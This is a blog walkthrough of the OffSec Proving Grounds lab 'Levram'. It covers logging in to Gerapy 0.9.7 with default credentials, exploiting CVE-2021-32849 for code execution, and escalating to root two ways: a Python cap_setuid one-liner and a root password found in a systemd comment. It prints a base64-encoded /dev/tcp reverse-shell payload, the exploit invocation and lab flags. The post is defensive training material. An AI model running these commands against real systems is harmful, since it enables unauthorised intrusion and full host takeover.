---
layout: post
title: "Offsec Proving Grounds - Levram Walkthrough"
subtitle: "Medium Difficulty"
date: 2025-12-26
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, gerapy, cve-2021-32849, rce, python-capabilities, privilege-escalation, linux]
img: ":2025-12-26/Pasted-image-20251226163706.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**Challenge/Lab:** Offsec Proving Grounds - Levram  
**Platform:** OffSec Labs  
**Difficulty:** Medium  
**Status:** ✅ Complete

### Summary

In this walkthrough, we exploit a Gerapy instance vulnerable to authenticated RCE (CVE-2021-32849). After gaining initial access, we discover two different privilege escalation paths: exploiting Python capabilities to gain root access, or finding hardcoded credentials in a systemd service file.

**OS:** Linux (Ubuntu)

**Flags:**
- local.txt: `76a0c7478dc6dea972d16f304bbaf488`
- proof.txt: `ab08c2c36644d3950bfd8c496a6b6594`

---

## Reconnaissance & Enumeration

### Initial Scan

We begin with a full port scan using `rustscan`:

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

**Results:**

```
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 61 OpenSSH 8.9p1 Ubuntu 3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 b9:bc:8f:01:3f:85:5d:f9:5c:d9:fb:b6:15:a0:1e:74 (ECDSA)
|   256 53:d9:7f:3d:22:8a:fd:57:98:fe:6b:1a:4c:ac:79:67 (ED25519)
8000/tcp open  http    syn-ack ttl 61 WSGIServer 0.2 (Python 3.10.6)
|_http-cors: GET POST PUT DELETE OPTIONS PATCH
|_http-server-header: WSGIServer/0.2 CPython/3.10.6
|_http-title: Gerapy
```

**Findings:**
- Port 22 (SSH) - OpenSSH 8.9p1 Ubuntu
- Port 8000 (HTTP) - WSGIServer 0.2 running Python 3.10.6 with Gerapy

### Web Service Enumeration

Visiting the website on port 8000, we find a Gerapy instance:

![:gerapy-home](:2025-12-26/Pasted-image-20251226163706.png)

Gerapy is an open-source distributed crawler management framework based on Scrapy, Scrapyd, Django, and Vue.js.

**GitHub Repository:** [https://github.com/Gerapy/Gerapy](https://github.com/Gerapy/Gerapy)

The login page requires authentication:

![:gerapy-login](:2025-12-26/Pasted-image-20251226163716.png)

Testing default credentials `admin:admin`:

![:gerapy-dashboard](:2025-12-26/Pasted-image-20251226163755.png)

**Success!** We can log in with default credentials.

Examining the footer, we identify the Gerapy version:

![:gerapy-version](:2025-12-26/Pasted-image-20251226163854.png)

```
Copyright © 2022 Gerapy v0.9.7 All Rights Reserved.
```

---

## Vulnerability Analysis

### Vulnerability Research

Searching for Gerapy CVEs:

![:cve-search](:2025-12-26/Pasted-image-20251226163922.png)

**CVE Details:** [https://www.cvedetails.com/vulnerability-list/vendor_id-24335/Gerapy.html](https://www.cvedetails.com/vulnerability-list/vendor_id-24335/Gerapy.html)

We find two authenticated RCE vulnerabilities:

1. **CVE-2021-32849** - Affects versions < v0.9.9 (Higher CVSS Score)
2. **CVE-2021-43857** - Affects versions < v0.9.8

Since our target is running v0.9.7, both vulnerabilities apply. We'll focus on **CVE-2021-32849** due to its higher severity.

### Vulnerability Identified

**Type:** Authenticated Remote Code Execution (CVE-2021-32849)  
**Severity:** Critical  
**Affected Versions:** Gerapy < v0.9.9

---

## Exploitation

### Tools Used

| Tool | Purpose |
|------|---------|
| rustscan | Port scanning |
| CVE-2021-32849 exploit | Automated RCE exploitation |
| netcat | Reverse shell listener |
| linpeas | Linux privilege escalation enumeration |

### Step 1: Exploiting CVE-2021-32849

An exploit is available on GitHub:

**Exploit:** [https://github.com/lowkey0808/cve-2021-32849](https://github.com/lowkey0808/cve-2021-32849)

Download and test the exploit with a simple command:

```bash
python3 CVE-2021-32849.py -u http://192.168.217.24:8000 -U admin -P admin -r 172.17.0.1 -p 1337 -c id
```

![:exploit-test](:2025-12-26/Pasted-image-20251226164043.png)

Set up a netcat listener:

```bash
nc -lvp 1337
```

**Response:**

```
Ncat: Version 7.91 ( https://nmap.org/ncat )
Ncat: Listening on :::1337
Ncat: Listening on 0.0.0.0:1337
Ncat: Connection from 172.25.0.2.
Ncat: Connection from 172.25.0.2:44698.
GET /?uid=0(root) HTTP/1.1
Host: 172.17.0.1:1337
User-Agent: curl/7.64.0
Accept: */*
```

![:rce-confirmed](:2025-12-26/Pasted-image-20251226164208.png)

Success! We have confirmed RCE.

### Step 2: Obtaining a Reverse Shell

Generate a reverse shell payload using [RevShells](https://www.revshells.com/):

```bash
sh -i >& /dev/tcp/172.17.0.1/1337 0>&1
```

Base64 encode the payload:

```bash
echo "sh -i >& /dev/tcp/172.17.0.1/1337 0>&1" | base64
# Result: c2ggLWkgPiYgL2Rldi90Y3AvMTcyLjE3LjAuMS8xMzM3IDA+JjE=
```

Execute the exploit with the reverse shell payload:

```bash
python3 CVE-2021-32849.py -u http://192.168.217.24:8000 -U admin -P admin -r 172.17.0.1 -p 1337 -c "echo c2ggLWkgPiYgL2Rldi90Y3AvMTcyLjE3LjAuMS8xMzM3IDA+JjE= |base64 --decode|bash"
```

![:reverse-shell](:2025-12-26/Pasted-image-20251226164352.png)

**Listener output:**

```
❯ ncat -nvlp 1337
Ncat: Version 7.93 ( https://nmap.org/ncat )
Ncat: Listening on :::1337
Ncat: Listening on 0.0.0.0:1337
Ncat: Connection from 192.168.217.24.
Ncat: Connection from 192.168.217.24:40498.
sh: 0: can't access tty; job control turned off
$ id
uid=1000(app) gid=1000(app) groups=1000(app)
```

We now have a shell as the `app` user!

### Step 3: Capturing the User Flag

```bash
$ cat /home/app/local.txt
76a0c7478dc6dea972d16f304bbaf488
```

---

## Post-Exploitation

### Access Achieved

**User:** app → root  
**Privilege Level:** User → Root (via Python capabilities or hardcoded credentials)

### Privilege Escalation

We discover **two different methods** to escalate privileges to root.

---

## Privilege Escalation - Method 1: Python Capabilities

#### Enumerating Capabilities

Running linpeas reveals interesting capabilities:

![:linpeas-capabilities](:2025-12-26/Pasted-image-20251226170435.png)

Manually checking for binaries with capabilities:

```bash
$ getcap -r / 2>/dev/null
/snap/core20/1518/usr/bin/ping cap_net_raw=ep
/snap/core20/1891/usr/bin/ping cap_net_raw=ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper cap_net_bind_service,cap_net_admin=ep
/usr/bin/mtr-packet cap_net_raw=ep
/usr/bin/python3.10 cap_setuid=ep
/usr/bin/ping cap_net_raw=ep
```

**Critical finding:** `/usr/bin/python3.10` has the `cap_setuid=ep` capability!

This capability allows Python to change the effective user ID, which we can abuse to become root.

#### Exploiting Python Capabilities

According to [GTFOBins - Python Capabilities](https://gtfobins.github.io/gtfobins/python/#capabilities):

![:gtfobins-python](:2025-12-26/Pasted-image-20251226170304.png)

Execute the privilege escalation:

```bash
$ /usr/bin/python3.10 -c 'import os; os.setuid(0); os.system("/bin/bash -i")'
bash: cannot set terminal process group (845): Inappropriate ioctl for device
bash: no job control in this shell
root@ubuntu:~/gerapy# id
uid=0(root) gid=1000(app) groups=1000(app)
```

![:root-shell-method1](:2025-12-26/Pasted-image-20251226170010.png)

**Success!** We now have root access!

#### Capturing the Root Flag

```bash
root@ubuntu:~/gerapy# cat /root/proof.txt
ab08c2c36644d3950bfd8c496a6b6594
```

![:proof-flag-method1](:2025-12-26/Pasted-image-20251226170019.png)

---

## Privilege Escalation - Method 2: Hardcoded Credentials

#### Enumerating Systemd Services

Checking the running services:

```bash
$ systemctl status app
● app.service - Gerapy app service
     Loaded: loaded (/etc/systemd/system/app.service; enabled; vendor preset: enabled)
     Active: active (running) since Fri 2023-06-16 03:59:42 CST; 2 weeks 3 days ago
   Main PID: 845 (bash)
      Tasks: 11 (limit: 2234)
     Memory: 119.3M
```

![:systemd-service](:2025-12-26/Pasted-image-20251226170043.png)

The service is defined in `/etc/systemd/system/app.service`.

#### Discovering Hardcoded Credentials

Reading the service file:

```bash
$ cat /etc/systemd/system/app.service
[Unit]
Description=Gerapy app service

# root:4!m?C%7k@Xb?XNH0!>6K

[Service]
User=app
Type=simple
ExecStart=/bin/bash /home/app/run.sh

[Install]
WantedBy=multi-user.target
```

![:hardcoded-password](:2025-12-26/Pasted-image-20251226171255.png)

**Critical finding:** The root password is hardcoded in a comment!

```
root:4!m?C%7k@Xb?XNH0!>6K
```

#### Switching to Root

```bash
$ su root
Password: 4!m?C%7k@Xb?XNH0!>6K
bash -i
bash: cannot set terminal process group (845): Inappropriate ioctl for device
bash: no job control in this shell
root@ubuntu:/home/app/gerapy# id
uid=0(root) gid=0(root) groups=0(root)
```

![:root-shell-method2](:2025-12-26/Pasted-image-20251226171318.png)

**Success!** We have root access via password authentication!

#### Capturing the Root Flag

```bash
root@ubuntu:/home/app/gerapy# cat /root/proof.txt
ab08c2c36644d3950bfd8c496a6b6594
```

![:proof-flag-method2](:2025-12-26/Pasted-image-20251226171413.png)

---

## Key Findings & Lessons Learned

### What Worked Well
- **Default credentials** provided immediate access to the Gerapy dashboard
- **Version disclosure** in the footer helped identify applicable CVEs
- **Public exploit availability** made RCE exploitation straightforward
- **Multiple privilege escalation paths** provided redundancy and learning opportunities
- **Linpeas enumeration** quickly identified the Python capabilities vulnerability

### Challenges Encountered
- **Challenge:** Understanding how Linux capabilities work and how to exploit them
- **Resolution:** Consulted GTFOBins and HackingArticles for exploitation techniques

- **Challenge:** Discovering the hardcoded credentials in the systemd service file
- **Resolution:** Thorough enumeration of system configuration files revealed the password

### Key Takeaways
- Always test default credentials on web applications
- Version disclosure can significantly aid vulnerability research
- Linux capabilities can be as dangerous as SUID binaries when misconfigured
- Never hardcode credentials in configuration files, especially in comments
- Systemd service files should be reviewed during privilege escalation enumeration
- Multiple privilege escalation paths often exist - thorough enumeration is key

### Security Recommendations
1. **Change Default Credentials:** Immediately change default credentials on all applications
2. **Update Software:** Keep all software updated to patch known vulnerabilities
3. **Restrict Capabilities:** Avoid granting `cap_setuid` to interpreters like Python
4. **Secure Configuration Files:** Never store credentials in configuration files
5. **File Permissions:** Restrict access to sensitive systemd service files
6. **Principle of Least Privilege:** Run applications with minimal required permissions
7. **Security Audits:** Regularly audit system configurations for security issues

---

## References

- [Gerapy GitHub Repository](https://github.com/Gerapy/Gerapy)
- [CVE-2021-32849 Exploit](https://github.com/lowkey0808/cve-2021-32849)
- [CVE Details - Gerapy](https://www.cvedetails.com/vulnerability-list/vendor_id-24335/Gerapy.html)
- [GTFOBins - Python Capabilities](https://gtfobins.github.io/gtfobins/python/#capabilities)
- [HackingArticles - Linux Privilege Escalation Using Capabilities](https://www.hackingarticles.in/linux-privilege-escalation-using-capabilities/)
- [RevShells - Reverse Shell Generator](https://www.revshells.com/)

---

**Status:** ✅ Complete  
**Last Updated:** 2025-12-26
